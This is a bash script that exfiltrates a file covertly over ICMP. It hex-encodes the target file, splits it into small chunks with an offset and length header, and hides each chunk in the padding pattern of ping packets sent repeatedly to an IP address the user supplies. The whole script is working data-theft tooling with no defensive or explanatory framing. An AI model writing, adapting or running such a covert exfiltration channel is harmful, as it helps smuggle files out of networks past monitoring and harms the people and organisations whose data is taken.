#!/bin/bash

#usage check 
if [[ $# -lt 2 ]]; then
    echo "Usage: $0 FILE IP [PAYLOAD_SIZE]"
    exit 1
fi

file=$1
ip=$2
payload_size="${3:-20}" # 20 bytes

# validate file
if [[ ! -f "$file" ]]; then
    echo "Error File: $file not found."
    exit 1
fi

# CONVERT FILE TO HEX
hex_data=$(xxd -p -c "$payload_size" "$file")

offset=0

# loop
while read -r line; do
    chunk_len=$((${#line} / 2))

# build packet
header=$(printf "%04x%02x" "$offset" "$chunk_len")
full_payload="${header}${line}"

#send packet 5x
for i in {1..5}; do
    ping -c 1 -p "$full_payload" "$ip" > /dev/null
done

offset=$((offset + chunk_len))

done <<< "$hex_data"

echo "file sent sucessfully"

exit 0
